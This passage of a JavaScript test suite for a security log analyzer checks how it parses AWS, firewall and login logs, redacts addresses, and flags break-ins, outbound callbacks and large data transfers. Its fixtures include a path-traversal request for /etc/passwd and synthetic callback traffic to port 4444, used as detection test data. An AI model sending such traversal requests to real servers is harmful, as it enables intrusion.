  for(const [field,query,value] of [['policy','palorule',e.fields.policy],['app','paloapp','ssl'],['paloSerial','paloserial','007951000000001'],['paloVsys','palovsys','vsys1'],['paloFromZone','palofromzone','trust'],['paloToZone','palotozone','untrust']]){
    assert.equal(eventFieldFilter(e,field,value),query+':'+value);
    assert.equal(eventFieldFilter(events[1],field,value),query+':'+value);
    assert.equal(eventFieldFilter(events[5],field,value),null);
  }
  assert.deepEqual(match(exactEntityQuery('palorule',e.fields.policy)),[1,2,3]);
  assert.deepEqual(match(narrowEventQuery('paloserial:=007951000000001',eventFieldFilter(e,'policy',e.fields.policy))),[1,2]);
  assert.deepEqual(match('palovsys:=vsys2 palofromzone:=other'),[4]);
  assert.deepEqual(match('firewallpolicy:=7'),[6]);
  assert.equal(eventFieldFilter(events[4],'policy','-'),null);
  assert.equal(eventFieldFilter(events[4],'alert','Unnamed alert'),null);
  assert.deepEqual(match('alertname:="Unnamed alert"'),[]);
});

test('pasted logs are named before they are investigated', () => {
  const first = id => recognize(SCENARIOS.find(s => s.id === id).text)[0];
  const expected = { classic: 'Linux', windows: 'Windows', attachment: 'Windows', antivirus: 'Windows', poster: 'IIS', email: 'Microsoft 365', app: 'Microsoft Entra', workspace: 'Google Workspace', prompts: 'Okta', github: 'GitHub',
    cloud: 'AWS', robot: 'Google Cloud', k8s: 'Kubernetes', router: 'Cisco', vpn: 'Cisco', fortigate: 'FortiGate', paloalto: 'Palo Alto', pfsense: 'pfSense or OPNsense', mikrotik: 'MikroTik', openvpn: 'OpenVPN', camera: 'Suricata or Snort', dns: 'DNS', mailbox: 'Email server',
    homeserver: 'Home server', wordpress: 'Website', database: 'PostgreSQL', mysql: 'MySQL' };
  for (const [id, name] of Object.entries(expected)) assert.equal(first(id), name, id);
  // Every reader has a name, so nothing shows as "undefined".
  for (const s of SCENARIOS) assert.ok(recognize(s.text).every(name => typeof name === 'string'), s.id);
  // A cloud export is one long record until it's split.
  const cloud = SCENARIOS.find(s => s.id === 'cloud').text.split('\n').map(line => JSON.parse(line));
  assert.deepEqual(recognize(JSON.stringify({ Records: cloud }, null, 2)), ['AWS']);
});

test('text that is no log is said so, and only when all of it was looked at', () => {
  assert.equal(recognize(' \n'), null);
  assert.deepEqual(recognize('Dear diary,\nnothing happened today.'), []);
  assert.equal(recognize('Dear diary,\n'.repeat(1000)), null);
  assert.equal(recognizedWords(null), '');
  assert.equal(recognizedWords([]), ' · not a log Signal knows');
  assert.equal(recognizedWords(['Linux', 'Website']), ' · Linux, Website');
  assert.equal(recognizedWords(['A', 'B', 'C', 'D', 'E']), ' · A, B, C +2');
});

// AWS load balancers and VPC Flow Logs.
const awsFlow = (from, to, sport, dport, bytes = 60, { act = 'ACCEPT', at = 1766455200, status = 'OK' } = {}) => `2 123456789012 eni-0a1b2c3d ${from} ${to} ${sport} ${dport} 6 4 ${bytes} ${at} ${at + 58} ${act} ${status}`;
const awsWeb = (path, { status = 200, src = '203.0.113.64', target = '10.0.1.15:80', at = '2025-12-23T01:59:00.123456Z' } = {}) => `https ${at} app/web/50dc ${src}:39000 ${target} 0.001 0.012 0.000 ${status} ${status} 412 1874 "GET https://shop.example:443${path} HTTP/2.0" "curl/8" TLS TLSv1.3`;

test('AWS load balancers: requests, the server that answered, and visitors who left early', () => {
  const [e] = parseLogs(awsWeb('/a?b=1')).events;
  assert.deepEqual([e.parser, e.type, e.src, e.fields.dst, e.fields.site, e.fields.path, e.fields.status, e.fields.bytes, e.time.clock, e.host], ['aws', 'Web request', '203.0.113.64', '10.0.1.15', 'shop.example', '/a?b=1', 200, 1874, 'abs', undefined]);
  const [left] = parseLogs(awsWeb('/', { status: '-', target: '-' })).events;
  assert.deepEqual([left.outcome, left.fields.status, left.fields.dst], [null, undefined, undefined]);
  const [classic] = parseLogs('2026-12-23T02:00:00.943958Z my-elb 192.0.2.140:2817 10.0.0.1:80 0.000073 0.001048 0.000057 404 404 0 29 "GET http://www.example.com:80/old HTTP/1.1" "curl/7.38.0" - -').events;
  assert.deepEqual([classic.src, classic.fields.path, classic.fields.status, classic.fields.dst, classic.host], ['192.0.2.140', '/old', 404, '10.0.0.1', undefined]);
  assert.equal(parseLogs(awsWeb('/', { src: '999.0.0.1' })).events.length, 0);
});

test('VPC Flow Logs: the default format, a heading, CloudWatch lines, gaps and damaged lines', () => {
  const one = line => parseLogs(line).events[0];
  const e = one(awsFlow('203.0.113.5', '10.0.1.15', 50123, 22));
  assert.deepEqual([e.parser, e.type, e.fields.dport, e.fields.proto, e.fields.inbound, new Date(e.time.time).toISOString()], ['aws', 'Firewall allow', 22, 'TCP', true, '2025-12-23T02:00:00.000Z']);
  assert.equal(one(`2025-12-23T02:01:00+00:00 eni-0a1b2c3d-all ${awsFlow('203.0.113.5', '10.0.1.15', 50123, 22, 60, { act: 'REJECT' })}`).type, 'Firewall deny');
  const own = parseLogs('start srcaddr dstaddr srcport dstport action tcp-flags\n1766455200 10.0.1.15 198.51.100.9 50123 443 ACCEPT 2\n1766455200 198.51.100.9 10.0.1.15 443 50123 ACCEPT 18');
  assert.deepEqual([own.lines.length, own.unparsed.length, ...own.events.map(e => e.type)], [2, 0, 'Firewall allow', 'Network answer']);
  assert.match(one('2 123456789012 eni-0a1b2c3d - - - - - - - 1766455200 1766455258 - SKIPDATA').fields.message, /missed/);
  for (const bad of [awsFlow('10.0.1', '10.0.1.15', 1, 2), awsFlow('10.0.1.1', '10.0.1.15', 1, 2, 60, { act: 'MAYBE' }), awsFlow('10.0.1.1', '10.0.1.15', 1, 2).replace('1766455200', 'x')]) assert.equal(parseLogs(bad).unparsed.length, 1, bad);
});

test('VPC packet endpoints and direction are exact optional evidence, not inferred ownership', () => {
  const header='version account-id interface-id srcaddr dstaddr srcport dstport protocol packets bytes start end action log-status pkt-srcaddr pkt-dstaddr flow-direction';
  const a=awsFlow('10.0.1.15','2001:db8::49',50123,443,150e6)+' 2001:db8::19 2001:db8::29 egress';
  const b=awsFlow('10.0.1.16','2001:db8::49',0,0)+' 2001:db8::19 2001:db8::39 ingress';
  const c=awsFlow('10.0.1.17','2001:db8::59','-','-')+' - - -';
  const bad=[
    awsFlow('::::','10.0.1.15',1,2)+' - - -',
    awsFlow('10.0.1.15','2001:db8:::4',1,2)+' - - -',
    awsFlow('10.0.1.15','10.0.1.16',65536,443)+' - - -',
    awsFlow('10.0.1.15','10.0.1.16',1,'x')+' - - -',
    awsFlow('10.0.1.15','10.0.1.16',1,443)+' 2001:db8:::4 - -',
    awsFlow('10.0.1.15','10.0.1.16',1,443)+' - - outward'
  ];
  const r=analyze([header,a,b,c,...bad].join('\n')), [first,zero,missing]=r.events;
  assert.deepEqual(r.events.map(e=>e.n),[2,3,4]);
  assert.deepEqual(r.unparsed.map(e=>e.n),[5,6,7,8,9,10]);
  assert.deepEqual([first.src,first.fields.dst,first.fields.awsPacketSrc,first.fields.awsPacketDst,first.fields.awsSourcePort,first.fields.awsDirection],['10.0.1.15','2001:db8::49','2001:db8::19','2001:db8::29',50123,'egress']);
  assert.deepEqual([zero.fields.awsSourcePort,zero.fields.dport,missing.fields.awsSourcePort,missing.fields.dport,missing.fields.awsPacketSrc,missing.fields.awsPacketDst,missing.fields.awsDirection],[0,0,undefined,undefined,undefined,undefined,undefined]);
  assert.deepEqual(r.events.filter(compile('awspacketsrc:=2001:db8::19')).map(e=>e.n),[2,3]);
  assert.deepEqual(r.events.filter(compile('awspacketdst:=2001:db8::29 awsdirection:=egress')).map(e=>e.n),[2]);
  assert.deepEqual(r.events.filter(compile('awssourceport:=0 port:=0')).map(e=>e.n),[3]);
  assert.deepEqual(r.events.filter(compile('src:=2001:db8::19')).map(e=>e.n),[],'packet metadata never replaces recorded source');
  assert.equal(eventFieldFilter(first,'awsPacketSrc',first.fields.awsPacketSrc),'awspacketsrc:2001:db8::19');
  assert.equal(eventFieldFilter(first,'awsPacketDst',first.fields.awsPacketDst),'awspacketdst:2001:db8::29');
  assert.equal(eventFieldFilter(zero,'awsSourcePort',0),'awssourceport:0');
  assert.equal(eventFieldFilter(first,'awsDirection','egress'),'awsdirection:egress');
  assert.equal(eventFieldFilter(missing,'awsPacketDst',undefined),null);
  const transfer=r.findings.find(f=>f.rule.id==='data-out');
  assert.equal(transfer.key,'10.0.1.15');
  assert.deepEqual(transfer.evidence.map(e=>e.n),[2]);
  assert.match(transfer.title,/2001:db8::49/,'packet address does not replace the interface-record destination');
  assert.equal(one(awsFlow('2001:db8:abcd:1::1','::ffff:192.0.2.1',65535,65535)).src,'2001:db8:abcd:1::1');
  assert.equal(parseLogs(awsWeb('/',{src:'::::'})).unparsed.length,1);
});

test('IPv6 interface and packet-only addresses stay hidden in every redacted report', () => {
  const header='version account-id interface-id srcaddr dstaddr srcport dstport protocol packets bytes start end action log-status pkt-srcaddr pkt-dstaddr flow-direction';
  const flow=awsFlow('10.0.1.15','2001:db8::49',50123,443,150e6)+' 2001:db8::19 2001:db8::29 egress';
  const invalid=awsFlow('2001:db8::89','10.0.1.15',65536,443)+' - - -';
  const raw='unread sample [2001:db8::fa], 2026-12-24T02:13:04Z';
  const log=[header,flow,invalid,raw].join('\n'), r=analyze(log), fn=makeRedactor(r.events,r.lines);
  const c={...r,log,name:'Redacted case',verdicts:{},notes:{},caseNotes:'',cfg:DEFAULTS};
  const md=fn(toMarkdown(c)), json=JSON.stringify(redactDeep(JSON.parse(toJSON(c,{redacted:true})),fn));
  const parts=answerParts(c,fn), pictureText=[parts.name,parts.title,parts.text,parts.heading,...parts.steps,...parts.next].join(' ');
  for(const output of [md,json,toCSV(c,fn),toHTML(c,md),numberedLogText(r.lines,fn),findingEvidenceText(r.findings[0],fn),JSON.stringify(toNavigator(c,fn)),pictureText,fn(toMessage(c))]) {
    for(const ip of ['10.0.1.15','2001:db8::49','2001:db8::19','2001:db8::29','2001:db8::89','2001:db8::fa'])
      assert.ok(!output.includes(ip),`redacted output exposed ${ip}`);
  }
  assert.match(fn(raw),/2026-12-24T02:13:04Z/,'ordinary timestamp remains intact');
  assert.equal(fn.reverse(fn(flow)),flow);
  assert.match(JSON.parse(json).events[0].fields.awsPacketSrc,/^ip-\d+$/);
  assert.notEqual(JSON.parse(json).events[0].fields.awsPacketSrc,JSON.parse(json).events[0].fields.dst);
  assert.match(toJSON(c),/2001:db8::19/,'unredacted data remains exact');
});

test('VPC Flow Logs: an answer is not a new connection', () => {
  const type = (...a) => parseLogs(awsFlow(...a)).events[0].type;
  assert.equal(type('10.0.1.15', '203.0.113.5', 443, 4444), 'Network answer', 'a visitor who happened to use port 4444');
  assert.equal(type('10.0.1.15', '203.0.113.5', 3389, 50123), 'Network answer');
  assert.equal(type('10.0.1.15', '203.0.113.5', 50123, 4444), 'Firewall allow');
  assert.ok(!analyze(awsFlow('10.0.1.15', '203.0.113.5', 443, 4444)).findings.some(f => f.rule.id === 'c2-port'));
});

test('a large transfer out is flagged, but website answers, inside copies and slow ones are not', () => {
  const out = lines => analyze(lines.join('\n')).findings.filter(f => f.rule.id === 'data-out');
  const [f] = out([awsFlow('10.0.1.15', '198.51.100.9', 50123, 443, 60e6), awsFlow('10.0.1.15', '198.51.100.9', 50124, 443, 50e6, { at: 1766456000 })]);
  assert.equal(f.title, '110 MB sent from 10.0.1.15 to 198.51.100.9'); assert.equal(f.evidence.length, 2);
  assert.equal(out([awsFlow('10.0.1.15', '198.51.100.9', 22, 50123, 150e6)]).length, 1, 'files copied out over SSH');
  assert.equal(out([awsFlow('10.0.1.15', '198.51.100.9', 443, 50123, 900e6)]).length, 0, 'a visitor downloading');
  assert.equal(out([awsFlow('10.0.1.15', '10.0.2.20', 50123, 443, 900e6)]).length, 0, 'inside the network');
  assert.equal(out([awsFlow('10.0.1.15', '198.51.100.9', 50123, 443, 900e6, { act: 'REJECT' })]).length, 0, 'blocked');
  assert.equal(out([awsFlow('10.0.1.15', '198.51.100.9', 50123, 443, 60e6), awsFlow('10.0.1.15', '198.51.100.9', 50124, 443, 60e6, { at: 1766455200 + 7200 })]).length, 0, 'two hours apart');
});

test('what a server did after answering an attack joins the attacker, and only then', () => {
  const calls = awsFlow('10.0.1.15', '198.51.100.9', 50123, 4444), linked = lines => analyze(lines.join('\n')).findings.find(f => f.rule.id === 'c2-port').linkedVia;
  const path = '/print?file=../../../../etc/passwd';
  assert.match(linked([awsWeb(path), calls]), /10\.0\.1\.15 after a recorded non-error target response to an attack-looking request from 203\.0\.113\.64/);
  assert.equal(linked([awsWeb(path, { status: 403 }), calls]), undefined, 'the attack was refused');
  assert.equal(linked([awsWeb(path, { target: '10.0.1.16:80' }), calls]), undefined, 'another server');
  assert.equal(linked([awsWeb(path, { at: '2025-12-23T03:00:00Z' }), calls]), undefined, 'the attack came later');
});

test('a website break-in and what the server did next are one story', () => {
  const c = caseOf('museum'), s = c.storylines[0];
  assert.deepEqual(c.unparsed, []); assert.equal(shortAnswer(c).title, 'This looks like a break-in');
  assert.deepEqual(c.storylines.map(s => s.src), ['203.0.113.64']);
  for (const id of ['web-exploit', 'web-shell', 'c2-port', 'port-sweep', 'data-out']) assert.ok(s.findings.some(f => f.rule.id === id), id);
  assert.match(responsePlan(s).map(p => p.text).join('\n'), /Disconnect 10\.0\.1\.15[\s\S]*Stop your computers from reaching 198\.51\.100\.90/);
  assert.deepEqual(attackPath(s).map(p => p.items[0].name), ['203.0.113.64', '10.0.1.15']);
  assert.deepEqual(recognize(SCENARIOS.find(s => s.id === 'museum').text), ['AWS']);
  for (const e of c.events) assert.doesNotMatch(describeEvent(e), /undefined/);
});

test('AWS lines meant to stall the page stay quick', () => {
  const start = performance.now();
  for (const line of [`https 2025-12-23T02:00:00Z a ${'1:'.repeat(50000)}`, `srcaddr dstaddr ${'a '.repeat(50000)}!`, awsWeb('/').replace('curl', '\\'.repeat(50001))]) parseLogs(line);
  assert.ok(performance.now() - start < 1000);
});

test('VPC outbound volume does not combine duplicate records or unrelated interface/account scopes', () => {
  const a = awsFlow('10.0.1.15','198.51.100.9',50123,443,60e6);
  const b = awsFlow('10.0.1.15','198.51.100.9',50124,443,50e6,{at:1766456000});
  const findings = (...lines) => analyze(lines.join('\n')).findings.filter(f=>f.rule.id==='data-out');
  assert.deepEqual(findings(a,a),[]);
  assert.deepEqual(findings(a,'2025-12-23T02:01:00+00:00 eni-0a1b2c3d-all '+a),[]);
  assert.deepEqual(findings(a,b.replace('eni-0a1b2c3d','eni-0a1b2c3e')),[]);
  assert.deepEqual(findings(a,b.replace('123456789012','987654321098')),[]);
  assert.deepEqual(findings(a,b.replace('123456789012','unknown')),[]);
  const hit = findings(a,a,b)[0];
  assert.deepEqual(hit.evidence.map(e=>e.n),[1,3]);
  assert.equal(hit.title,'110 MB sent from 10.0.1.15 to 198.51.100.9');
  assert.match(hit.summary,/eni-0a1b2c3d/);
  const large = awsFlow('10.0.1.15','198.51.100.9',50123,443,150e6);
  assert.equal(findings(large,large)[0].evidence.length,1);
  assert.equal(findings(large.replace('123456789012','unknown'))[0].evidence.length,1);
  const header='start srcaddr dstaddr srcport dstport action bytes';
  assert.deepEqual(findings(header,'1766455200 10.0.1.15 198.51.100.9 50123 443 ACCEPT 60000000','1766455210 10.0.1.15 198.51.100.9 50124 443 ACCEPT 60000000'),[]);
});

test('AWS SKIPDATA gaps are visibly incomplete, distinct from NODATA and filterable by exact proof', () => {
  const gap = '2 123456789012 eni-a - - - - - - - 1766455200 1766455258 - SKIPDATA', noData = gap.replace('SKIPDATA','NODATA'), ok = awsFlow('203.0.113.5','10.0.1.15',50123,22);
  const r = analyze([gap,noData,ok].join('\n')), answer = shortAnswer(r);
  assert.equal(r.unparsed.length,0);
  assert.deepEqual([r.events[0].type,r.events[0].fields.flowStatus,r.events[0].fields.interface,r.events[0].fields.flowEnd],['Flow log gap','SKIPDATA','eni-a','2025-12-23T02:00:58.000Z']);
  assert.equal(answer.level,'medium');assert.equal(answer.title,'Some network traffic is missing');assert.match(answer.text,/missing network traffic in 1 flow log record\. These logs are incomplete/);
  assert.match(describeEvent(r.events[0]),/AWS missed some network traffic on eni-a/);
  const exported = { ...r, name:'gap',cfg:DEFAULTS,notes:{},verdicts:{},caseNotes:'',plan:{},log:[gap,noData,ok].join('\n') };
  assert.match(toMarkdown(exported),/These logs are incomplete/);
  assert.equal(JSON.parse(toJSON(exported)).stats.flowGaps,1);
  assert.deepEqual(r.events.filter(compile('flowstatus:=SKIPDATA')).map(e=>e.n),[1]);
  assert.deepEqual(r.events.filter(compile('awsinterface:=eni-a')).map(e=>e.n),[1,2]);
  assert.equal(eventFieldFilter(r.events[0],'flowStatus','SKIPDATA'),'flowstatus:SKIPDATA');
  assert.equal(eventFieldFilter(r.events[0],'interface','eni-a'),'awsinterface:eni-a');
  assert.doesNotMatch(shortAnswer(analyze(noData)).text,/missing network traffic|incomplete/);
  assert.equal(shortAnswer(analyze(noData)).level,'clear');
  const risky = awsFlow('10.0.1.15','198.51.100.9',50123,443,150e6), flagged = analyze([gap,risky].join('\n'));
  assert.match(shortAnswer(flagged).text,/missing network traffic/);
  assert.ok(flagged.findings.some(f=>f.rule.id==='data-out'));
});

test('AWS target response is separate from the load balancer and never proves exploit success', () => {
  const path = '/print?file=../../../../etc/passwd';
  const req = (code, targetCode, target='10.0.1.15:80', at='2025-12-23T01:59:00.123456Z') => awsWeb(path,{status:code,target,at}).replace(` ${code} ${code} 412 `,` ${code} ${targetCode} 412 `);
  const calls = awsFlow('10.0.1.15','198.51.100.9',50123,4444);
  const events = parseLogs([req(200,200),req(200,'-'),req(200,403),req(200,0).replace(' 200 0 412 ',' 200 000 412 '),req(200,200,'-')].join('\n')).events;
  assert.deepEqual(events.map(e=>e.fields.targetStatus),[200,undefined,403,0,200]);
  assert.equal(eventFieldFilter(events[0],'targetStatus',200),'targetstatus:200');
  assert.equal(eventFieldFilter(events[1],'targetStatus',200),null);
  assert.equal(eventFieldFilter(events[3],'targetStatus',0),'targetstatus:0');
  assert.equal(eventFieldFilter(events[0],'balancer','app/web/50dc'),'loadbalancer:app/web/50dc');
  assert.deepEqual(events.filter(compile('targetstatus:=200 loadbalancer:="app/web/50dc"')).map(e=>e.n),[1,5]);
  for(const raw of [req(200,'-'),req(200,403),req(200,200,'-'),req(200,200,'10.0.1.15:80','2025-12-23T02:00:00Z')]){
    const r=analyze([raw,calls].join('\n')), exp=r.findings.find(f=>f.rule.id==='web-exploit');
    if(!raw.includes('02:00:00Z'))assert.equal(exp.severity,3);
    assert.equal(r.findings.find(f=>f.rule.id==='c2-port').linkedVia,undefined);
  }
  const r=analyze([req(200,200),calls].join('\n'));
  assert.match(r.findings.find(f=>f.rule.id==='c2-port').linkedVia,/recorded non-error target response/);
  assert.match(narrate(r.storylines[0]).map(x=>x.text).join(' '),/not proof it worked/);
});

test('review downloads hide case filenames and recognized private details by default, without changing exact scope', () => {
  const known = { n: 1, src: '203.0.113.7', user: 'case-user', host: 'case-host', raw: 'case-host case-user 203.0.113.7' };
  const a = { n: 3, raw: 'marker case-host case-user 203.0.113.7 private@example.test' };
  const b = { n: 7, raw: 'marker 2001:db8::9 private@example.test' };
  const excluded = { n: 5, raw: 'unrelated 192.0.2.8' };
  const all = [known, a, excluded, b], fn = makeRedactor([known], all);
  const matches = filterBlindSpots([a, excluded, b], 'marker');
  for (const [name, redactedName] of [['private-client-unread-matches', 'signal-case-unread-matches'], ['signal-near-miss-2', 'signal-near-miss-2'], ['signal-finding-1-evidence', 'signal-finding-1-evidence']]) {
    const proof = { name, redactedName, evidence: matches };
    const hidden = reviewEvidenceFile(proof, true, fn);
    assert.equal(hidden.filename, redactedName + '-redacted.txt');
    assert.equal(hidden.text, 'L3\tmarker host-1 user-1 ip-1 user-2\nL7\tmarker ip-3 user-2\n');
    assert.doesNotMatch(hidden.text, /private|case-host|case-user|203\.0\.113\.7|2001:db8|unrelated/);
    assert.deepEqual(reviewEvidenceFile(proof, false, fn), { filename: name + '.txt', text: numberedLogText(matches) });
  }
});

test('saving all unread lines includes every original physical line, no recognized events or private title', () => {
  const raw = [
    '2026-12-27T18:00:01Z web-01 sshd[100]: Accepted publickey for case-user from 192.0.2.8 port 50200 ssh2',
    'not a supported format: case-user at 192.0.2.8',
    '',
    'unknown event 2001:db8::9 private@example.test',
  ].join('\n');
  const parsed = parseLogs(raw);
  assert.deepEqual(parsed.events.map(e => e.n), [1]);
  assert.deepEqual(parsed.unparsed.map(l => l.n), [2,4]);
  const proof = { name: 'private-client-unread-lines', redactedName: 'signal-case-unread-lines', evidence: parsed.unparsed };
  const hidden = reviewEvidenceFile(proof, true, makeRedactor(parsed.events, parsed.lines));
  assert.equal(hidden.filename, 'signal-case-unread-lines-redacted.txt');
  assert.deepEqual(hidden.text.trimEnd().split('\n').map(l => l.split('\t')[0]), ['L2','L4']);
  assert.doesNotMatch(hidden.text, /case-user|192\.0\.2\.8|2001:db8|private@example/);
  assert.equal(reviewEvidenceFile(proof, false).text, numberedLogText(parsed.unparsed));
});

test('new login sources require strictly earlier comparable proof and keep one stable finding per account/source', () => {
  const login = (at, src, user = 'ana') => `${at} host sshd[1]: Accepted publickey for ${user} from ${src} port 1 ssh2`;
  const abs = (i,src,user) => login(`2026-12-01T10:00:0${i}Z`,src,user);
  const local = (i,src,user) => login(`2026-12-01T10:00:0${i}`,src,user);
  const yearless = (i,src,user) => login(`Dec  1 10:00:0${i}`,src,user);
  const A = '10.0.0.5', B = '203.0.113.80', C = '192.0.2.8';
  const find = lines => runRules(parseLogs(lines.join('\n')).events, DEFAULTS).filter(f=>f.rule.id==='new-source');
  for (const [a,b] of [[abs, local], [abs, yearless], [local, yearless], [local,abs], [yearless,abs], [yearless,local]]) assert.deepEqual(find([a(0,A),b(1,B)]), []);
  for(const clock of [abs,local,yearless]) {
    assert.deepEqual(find([clock(0,A),clock(0,B),clock(1,B)]), [], 'equal first timestamps are not ordered');
    assert.deepEqual(find([clock(0,A,'other'),clock(1,B)]), [], 'another account is not prior proof');
    const real = find([clock(2,B),clock(0,A),clock(1,A)]);
    assert.deepEqual(real.map(f=>[f.key,f.evidence.map(e=>e.n)]), [['ana@'+B,[1,2]]], 'chronological proof despite reverse file order');
    const simultaneous = find([clock(0,A),clock(1,B),clock(1,C),clock(1,B)]);
    assert.deepEqual(simultaneous.map(f=>f.evidence.map(e=>e.n)),[[1,2],[1,3]],'new addresses at the same time only use strictly earlier proof');
  }
  const mixed = find([yearless(0,C),yearless(1,B),abs(0,A),abs(1,B)]);
  assert.deepEqual(mixed.map(f=>[f.id,f.evidence.map(e=>e.n)]), [['new-source:ana@'+B,[3,4]]],'prefer one coherent absolute proof and stable ID');
  const untimed = parseLogs([abs(0,A),abs(1,B)].join('\n')).events.map((e,i)=>i===0?{...e,time:null}:e);
  assert.ok(!runRules(untimed,DEFAULTS).some(f=>f.rule.id==='new-source'),'missing timestamp cannot establish earlier proof');
});

// Findings in plain sentences, for the Simple view.
test('every built-in finding in every scenario has its own plain sentence', () => {
  for (const s of SCENARIOS) for (const f of caseOf(s.id).findings) {
    const text = says(f);
    if (!text) { assert.equal(storyClock({ findings: [f] }), null, `${s.id}: ${f.rule.id} has no sentence`); continue; }
    assert.match(text, /^\S.*[^.]\.$/s, `${s.id}: ${text}`);
    assert.doesNotMatch(text.replace(/`[^`]*`/g, ''), /undefined|null|NaN|\bbaseline\b|\(\)|^Then /, `${s.id}: ${text}`);
  }
});

test('a finding on its own is not told as part of an attack', () => {
  const by = (id, rule) => says(caseOf(id).findings.find(f => f.rule.id === rule));
  assert.equal(by('breach', 'success-after-fail'), 'deploy logged in from 203.0.113.42 after 9 failed tries.');
  assert.equal(by('breach', 'account-change'), 'The account sysupdate was created or given more rights.');
  assert.equal(by('breach', 'baseline-login'), "deploy logged in from 203.0.113.42, which isn't in your logs from a normal day.");
});

test('a shared guessing attack names the accounts, not the addresses', () => {
  const all = SCENARIOS.flatMap(s => caseOf(s.id).findings).filter(f => f.rule.id === 'distributed');
  assert.ok(all.length);
  for (const f of all) { const text = says(f); assert.match(text, /guessing the passwords? for /); for (const src of new Set(f.evidence.map(e => e.src))) assert.ok(!text.includes(src), text); }
});

test('findings are found by the words the Simple view shows', () => {
  const f = caseOf('breach').findings.find(x => x.rule.id === 'web-scan'), shown = { ...f, says: says(f) };
  assert.equal(filterFindings([f], {}, 'all', 'weak spots').length, 0);
  assert.equal(filterFindings([shown], {}, 'all', 'weak spots').length, 1);
});

test('a finding whose times cannot be compared keeps its title', () => {
  const f = caseOf('breach').findings[0];
  assert.equal(says({ ...f, evidence: [f.evidence[0], { ...f.evidence[1], time: null }] }), null);
  assert.equal(says({ ...f, rule: { ...f.rule, id: 'custom-1' } }), null);
});

test('login review separates explicit trigger records from earlier supporting evidence', () => {
  const ssh = (m, what, user, src) => `2026-12-01T10:${String(m).padStart(2, '0')}:00Z office sshd[1]: ${what} publickey for ${user} from ${src} port 1 ssh2`;
  const text = [ssh(0,'Accepted','ana','10.0.0.5'), ssh(1,'Accepted','ana','10.0.0.5'),
    ssh(5,'Accepted','ana','203.0.113.80'), ssh(6,'Accepted','ana','203.0.113.80')].join('\n');
  const events = parseLogs(text).events, findings = runRules(events, DEFAULTS), newSource = findings.find(f=>f.rule.id==='new-source');
  assert.deepEqual(newSource.evidence.map(e=>e.n), [1,3], 'comparison proof remains intact');
  assert.deepEqual(newSource.triggerLines,[3], 'only the new-source login is the trigger');
  const all = whoLoggedIn(events,findings);
  assert.deepEqual(all,[{user:'ana',count:4,sources:['203.0.113.80','10.0.0.5'],flagged:true,flaggedCount:1}]);
  const q = ownerQuestionDetails('ana', events, findings);
  assert.deepEqual(q.lines,[3]);assert.equal(q.total,1);
  assert.match(q.text,/10:05:00 UTC/);assert.doesNotMatch(q.text,/10:00:00|10:01:00|10:06:00/);
  const other = { id:'independent', severity:3, evidence:[events[0]] };
  const both=ownerQuestionDetails('ana',events,[newSource,other]);
  assert.deepEqual(both.lines,[1,3],'an independent finding can still flag the comparison line');
  assert.deepEqual(ownerQuestionDetails('ana',events,[newSource,other],{[newSource.id]:'benign'}).lines,[1]);
  assert.equal(ownerQuestionDetails('ana',events,[newSource],{[newSource.id]:'benign'}),null);
  assert.equal(whoLoggedIn(events,[newSource,other])[0].flaggedCount,2,'unique line count');
  assert.equal(whoLoggedIn(events,[newSource,newSource])[0].flaggedCount,1,'duplicate finding does not double count');
});

test('reverse-ordered login proof never names a failed account as successful in the path, timing, indicators or response', () => {
  const line=(t,result,user)=>`2026-12-01T10:00:${t}Z office sshd[1]: ${result} password for ${user} from 203.0.113.80 port 1 ssh2`;
  const failures=[line('01','Failed','one'),line('02','Failed','two'),line('03','Failed','three')], win=line('30','Accepted','ana');
  const orders=[[...failures,win],[win,...failures],[failures[2],win,failures[0],failures[1]]];
  for(const lines of orders){
    const c=analyze(lines.join('\n')), f=c.findings.find(f=>f.rule.id==='success-after-fail'), story=c.storylines[0];
    assert.match(f.title,/Login as "ana"/);
    assert.equal(says(f),'ana logged in from 203.0.113.80 after 3 failed tries.');
    assert.match(narrate(story).map(p=>p.text).join(' '),/The guessing worked: ana logged in/);
    assert.doesNotMatch(narrate(story).map(p=>p.text).join(' '),/The guessing worked: (?:one|two|three) logged in/);
    assert.deepEqual(extractIndicators(c.findings,{}).accounts,['ana']);
    const response=responsePlan(story).map(p=>p.text).join(' ');
    assert.match(response,/Reset the password and sessions for ana/);
    assert.doesNotMatch(response,/Reset the password and sessions for (?:one|two|three)/);
    const path=attackPath(story);
    assert.equal(path.find(p=>p.kind==='user').items[0].name,'ana');
    assert.ok(!JSON.stringify(path).includes('"three"'));
    assert.deepEqual(attackPace(story),[{time:'29s',text:'from first try to login'}]);
    assert.deepEqual(f.evidence.map(e=>e.n),[1,2,3,4], 'physical evidence addresses remain unchanged');
  }
  for(const time of ['00','01','02','03']){
    const c=analyze([...failures,line(time,'Accepted','ana')].join('\n'));
    assert.ok(!c.findings.some(f=>f.rule.id==='success-after-fail'),'failed records at or after the login cannot supply the threshold');
  }
});

test('separate added log inputs cannot borrow database sessions or earlier guessing proof', () => {
  const connect=myTry(20,7,'root'), query=myLine(21,7,'Query','SELECT 1');
  const single=joinLogInputs([connect+'\r\n'+query+'\r\n']);
  assert.equal(single,connect+'\r\n'+query,'single-file content is unchanged except previous trailing-whitespace trim');
  const manual=parseLogs(single);
  assert.deepEqual(manual.events.map(e=>[e.type,e.user,e.fields.dbSession]),[['Successful login','root',1],['Database command','root',1]]);
  const joined=joinLogInputs([connect,query]);
  assert.equal(joined,connect+'\n'+INPUT_BOUNDARY+'\n'+query);
  const separated=parseLogs(joined);
  assert.deepEqual(separated.lines.map(l=>l.n),[1,3]);
  assert.deepEqual(separated.unparsed,[]);
  assert.deepEqual(separated.events.map(e=>[e.type,e.user,e.src,e.fields.dbSession]),[['Database connection opened','root','203.0.113.9',undefined],['Database command',undefined,undefined,undefined]]);
  const genuine=parseLogs(joinLogInputs([connect+'\n'+query,myTry(30,7,'other')+'\n'+myLine(31,7,'Query','SELECT 1')]));
  assert.deepEqual(genuine.events.map(e=>[e.n,e.user,e.fields.dbSession]),[[1,'root',1],[2,'root',1],[4,'other',4],[5,'other',4]]);
  const pg=pgIn(20,7).join('\n'), command=pgRun(30,7,'SELECT 1');
  const separatedPg=parseLogs(joinLogInputs([pg,command]));
  assert.equal(separatedPg.events.at(-1).src,undefined);
  assert.equal(separatedPg.events.at(-1).fields.dbSession,undefined);
  const guesses=myWrong(6).join('\n'), win=[connect,query].join('\n');
  assert.ok(myFind([guesses,win],'success-after-fail'));
  assert.ok(!myFind([joinLogInputs([guesses,win])],'success-after-fail'));
  const pgGuesses=pgWrong(6).join('\n'), pgWin=pgIn(20,7).join('\n');
  assert.ok(pgFind([pgGuesses,pgWin],'success-after-fail'));
